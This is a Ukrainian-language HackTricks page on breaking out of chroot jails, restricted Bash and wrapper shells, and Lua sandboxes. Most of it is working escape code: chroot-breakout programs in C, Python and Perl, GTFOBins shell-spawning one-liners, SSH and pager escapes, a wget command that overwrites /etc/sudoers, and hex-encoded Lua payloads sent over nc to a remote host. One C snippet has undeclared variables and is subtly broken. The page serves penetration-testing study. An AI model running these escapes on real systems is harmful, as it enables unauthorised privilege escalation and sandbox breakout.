# <span class="translation-source-anchor" id="втеча-з-jails"></span><span class="translation-source-anchor" id="escaping-from-jails"></span>Втеча з в’язниць

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Шукайте в** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **, чи можна виконати будь-який двійковий файл із властивістю «Shell»**

## <span class="translation-source-anchor" id="chroot-escapes"></span>Втеча з chroot

З [Вікіпедії](https://en.wikipedia.org/wiki/Chroot#Limitations): механізм chroot **не призначений для захисту** від навмисного втручання з боку **привілейованих** (**root**) **користувачів**. У більшості систем середовища chroot не працюють належним чином у вкладенні, і програми, запущені в chroot, **за наявності достатніх привілеїв можуть виконати повторний chroot, щоб вибратися**.\
Зазвичай це означає, що для втечі потрібно бути root усередині chroot.<sup>[[4]](#references)</sup>

> [!TIP]
> **Інструмент** [**chw00t**](https://github.com/earthquake/chw00t) створено для зловживання наведеними нижче сценаріями та виходу з `chroot`.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + поточний робочий каталог

> [!WARNING]
> Якщо ви маєте права **root** усередині chroot, то **можете втекти** , створивши **ще один chroot**. Це тому, що два chroot не можуть співіснувати (у Linux): якщо створити каталог, а потім **створити новий chroot** у цьому каталозі, перебуваючи **поза ним**, то ви опинитеся **поза новим chroot** , а отже, у файловій системі.
>
> Зазвичай це відбувається тому, що chroot НЕ переводить ваш робочий каталог у вказаний каталог, тож можна створити chroot, залишаючись поза ним.<sup>[[4]](#references)[[5]](#references)</sup>

Зазвичай у в’язниці chroot ви не знайдете двійкового файла `chroot`, але ви **можете скомпілювати, завантажити й виконати** двійковий файл:

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + збережений файловий дескриптор

> [!WARNING]
> Це схоже на попередній випадок, але тут **зловмисник зберігає файловий дескриптор поточного каталогу** , а потім **створює chroot у новому каталозі**. Нарешті, маючи **доступ** до цього **файлового дескриптора** **поза** chroot, він звертається до нього й **вибирається**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + fork + UDS (сокети домену Unix)

> [!WARNING]
> Файлові дескриптори можна передавати через сокети домену Unix, тож:
>
> - Створіть дочірній процес (fork)
> - Створіть UDS, щоб батьківський і дочірній процеси могли взаємодіяти
> - Запустити chroot у дочірньому процесі в іншій папці
> - У батьківському процесі створити FD папки, яка розташована поза chroot нового дочірнього процесу
> - Передати цей FD дочірньому процесу через UDS
> - Дочірній процес виконує chdir до цього FD і, оскільки він розташований поза його chroot, зможе вибратися з ізоляції.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>Root + монтування

> [!WARNING]
>
> - Монтування кореневого пристрою (/) у каталог усередині chroot
> - Виконання chroot до цього каталогу
>
> У Linux це можливо.<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - Змонтувати procfs у каталог усередині chroot (якщо його ще не змонтовано)
> - Знайти PID, у якого інший запис root/cwd, наприклад: /proc/1/root
> - Виконати chroot до цього запису.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### Root(?) + Fork

> [!WARNING]
>
> - Створити fork (дочірній процес), виконати chroot до іншої папки, розташованої глибше у файловій системі, і перейти до неї
> - У батьківському процесі перемістити папку, у якій перебуває дочірній процес, до папки, розташованої вище за chroot дочірнього процесу
> - Цей дочірній процес опиниться поза chroot.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - Можливість процесу під’єднатися за допомогою `ptrace` залежить від облікових даних, можливостей і ввімкнених модулів безпеки, таких як Yama; тому налагодження процесів того самого користувача може бути обмежене системною політикою.<sup>[[8]](#references)</sup>
> - Якщо під’єднання дозволено, можна скористатися ptrace для під’єднання до процесу й виконання в ньому шеллкоду ([див. цей приклад](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Ізоляція Bash

### <span class="translation-source-anchor" id="root--збережений-fd"></span><span class="translation-source-anchor" id="enumeration"></span>Розвідка

Отримати відомості про ізоляцію:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="зміна-path"></span><span class="translation-source-anchor" id="modify-path"></span>Змінити PATH

Перевірити, чи можна змінити змінну середовища PATH.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="using-vim"></span>Використання vim

Якщо доступний Vim, задайте для параметра `shell` оболонку, яку можна виконати, і викличте `:shell`.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="пейджери-та-переглядачі-довідки"></span><span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Пейджери та засоби перегляду довідки

У багатьох обмежених середовищах усе ще доступні **пейджери** або **засоби перегляду довідки** . Зазвичай їх легше використати, ніж намагатися перебудувати `PATH`.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

Якщо доступний `git`, його параметр `--paginate` надсилає вивід до `less` або `$PAGER`, що зручно, коли доступний вихід із пейджера.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Поширені однорядкові команди GTFOBins

Щойно з’ясуєте, які двійкові файли доступні, спершу перевірте очевидні способи запуску оболонки:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

Якщо ви можете лише **вставляти аргументи** в дозволену команду (а не запускати її довільно), також перевірте **GTFOArgs**.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="create-script"></span>Створення скрипту

Перевірте, чи можете створити виконуваний файл із вмістом _/bin/bash_

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="get-bash-from-ssh"></span>Отримання bash через SSH

Якщо ви підключаєтеся через SSH, часто можна попросити сервер запустити **іншу програму** замість обмеженої оболонки входу.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

Якщо `ssh` — один із небагатьох двійкових файлів, дозволених локально, пам’ятайте, що його також можна використати як **GTFOBin**; параметри `LocalCommand` і `ProxyCommand` запускають локально налаштовані допоміжні команди.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Оголошення

У Bash nameref перенаправляє присвоєння іншій змінній, а додавання елемента до `BASH_CMDS` додає цю команду до внутрішньої хеш-таблиці команд Bash.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

Параметр `-O` у Wget записує завантажений вміст у вказаний вихідний файл; якщо до цього шляху є доступ на запис, це дає змогу перезаписати, наприклад, файл `/etc/sudoers`.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Обмежені оболонки-обгортки (`git-shell`, `rssh`, `lshell`)

У деяких середовищах ви потрапляєте не в звичайну оболонку `rbash`, а в **обгортки** , наприклад `git-shell`, `rssh` або `lshell`:

- `git-shell` приймає лише серверні команди Git і все, що міститься в `~/git-shell-commands/`. Якщо цей каталог існує, виконайте `help`, щоб переглянути перелік дозволених користувацьких дій. Якщо у вас є можливість **записувати** туди, будь-який виконуваний файл, розміщений у цьому каталозі, стає доступним.<sup>[[3]](#references)</sup>
- `rssh` / `lshell` зазвичай дозволяють лише `scp`, `sftp`, `rsync` або операції в стилі Git. У таких випадках спершу зосередьтеся на **можливостях запису файлів** : завантажте `authorized_keys`, файл запуску оболонки або допоміжний скрипт у доступне для запису місце, а потім підключіться знову за допомогою `ssh -t ...`.
- Якщо обгортка лише фільтрує командний рядок, визначте доступні двійкові файли, а потім поверніться до **GTFOBins / GTFOArgs**.

### <span class="translation-source-anchor" id="інші-трюки"></span><span class="translation-source-anchor" id="other-tricks"></span>Інші хитрощі

Також див.:

- [**Fireshell Security — методи обходу обмежень оболонки Linux**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS — обхід обмежень оболонки Linux**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**Також може бути цікавою сторінка:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Ізоляція Python

Трюки для виходу з Python jail на цій сторінці:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Ізоляція Lua

На цій сторінці можна знайти глобальні функції, доступні в Lua: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

Стандартні функції `load`, `string.char` і `os.execute` можуть сформувати й виконати цей фрагмент коду, якщо вони доступні.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

Функцію таблиці також можна отримати за допомогою `rawget` замість синтаксису з крапкою.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Використовуйте `pairs`, щоб перебрати таблицю бібліотеки.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

Порядок, у якому `pairs` перебирає індекси таблиці, не визначений, тому не покладайтеся на те, що певна функція з’явиться першою. Якщо потрібно виконати одну конкретну функцію, можна здійснити перебір: завантажувати різні середовища Lua й викликати першу функцію бібліотеки.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Отримання інтерактивної оболонки Lua**: якщо ви працюєте в обмеженій оболонці Lua, можна отримати нову оболонку Lua (сподіваємося, без обмежень), викликавши `debug.debug()`, яка запускає інтерактивний режим.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Chw00t: як вийти з різних середовищ chroot (Балázs Bucsay, доповідь і слайди DeepSec)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [Довідник GNU Bash — обмежена оболонка](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) — сторінка посібника Linux](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t — інструмент для виходу з chroot](https://github.com/earthquake/chw00t)
- [6] [unix(7) — сторінка посібника Linux](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) — сторінка посібника Linux](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) — сторінка посібника Linux](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell — документація Vim](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Вбудовані команди Bash – довідковий посібник GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Змінні Bash – довідковий посібник GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [Посібник GNU Wget](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – сторінка посібника OpenBSD](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – сторінка посібника OpenBSD](https://man.openbsd.org/ssh_config)
- [16] [Довідковий посібник Lua 5.4](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: список векторів експлуатації ін’єкції аргументів](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
